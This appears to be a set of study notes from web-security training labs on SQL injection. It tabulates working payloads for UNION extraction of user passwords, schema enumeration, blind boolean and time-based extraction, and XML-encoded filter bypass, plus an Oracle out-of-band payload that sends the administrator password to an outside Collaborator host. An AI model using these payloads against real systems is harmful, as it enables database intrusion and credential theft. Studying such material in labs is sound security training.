# SQL injection

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| UNION attack, retrieving multiple values in a single column | `GET /filter?category=` (query reflected, 1 usable column) | `'+UNION+SELECT+NULL,username\|\|'~'\|\|password+FROM+users--` | Original query returns 2 cols but only one renders; concatenate user+pass into that one column with `\|\|` |
| Listing DB contents on non-Oracle databases | `GET /filter?category=` | `'UNION SELECT table_name,'a' FROM information_schema.tables--` then `column_name ... WHERE table_name='users_xxxx'--` then dump | `information_schema` enumerates tables/columns when names are randomised; walk tables → columns → data |
| Querying the database type and version | `GET /filter?category=` | `'UNION SELECT @@version,'a'--` (MySQL/MSSQL) or `version()` (Postgres) | Version string confirms the DBMS so you pick the right comment/concat syntax. Trailing `--+` (space) matters on Postgres |
| Blind SQL injection with conditional responses | `TrackingId` cookie; `Welcome back` shown when query returns rows | `' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a` (Intruder over position + a-z0-9) | Boolean oracle: presence of `Welcome back` leaks one char at a time. First find length with `LENGTH(password)>n` |
| Blind SQL injection with time delays | `TrackingId` cookie, no visible difference | `'%3BSELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--` | No boolean oracle, so use response time. `CASE WHEN <cond> THEN pg_sleep(10)` turns a true/false test into a 10s delay (Postgres) |
| Blind SQL injection with OOB data exfiltration | `TrackingId` cookie (Oracle) | `' UNION SELECT EXTRACTVALUE(xmltype('<?xml ...><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'\|\|(SELECT password FROM users WHERE username='Administrator')\|\|'.BURP.oastify.com/"> %remote;]>'),'/l') FROM dual--` | Concatenate the stolen password into a DNS name sent to Collaborator — one request exfiltrates the whole value, no char-by-char |
| Filter bypass via XML encoding | `POST /product/stock`, `storeId` in XML body | HTML-entity-encode `UNION SELECT username\|\|'~'\|\|password FROM users` (e.g. `&#x55;...`) inside `<storeId>` | WAF sees encoded entities, the XML parser decodes them before the query runs |

## Notes

- Add a single `'` to trigger an error → confirms injectable.
- Find column count with `ORDER BY n` (increment to error) or `UNION SELECT NULL,NULL,...`.
- `NULL` is type-agnostic — use it while counting columns, then swap in a string column for data.
- Golden rule: **don't guess the schema, enumerate it** with `information_schema` (or `all_tables` on Oracle, names in UPPERCASE).
- OOB is preferred when available: high success rate, direct exfiltration vs hundreds of requests for boolean/time-based. DNS labels max 63 chars / 253 total — hex-encode and chunk long values.
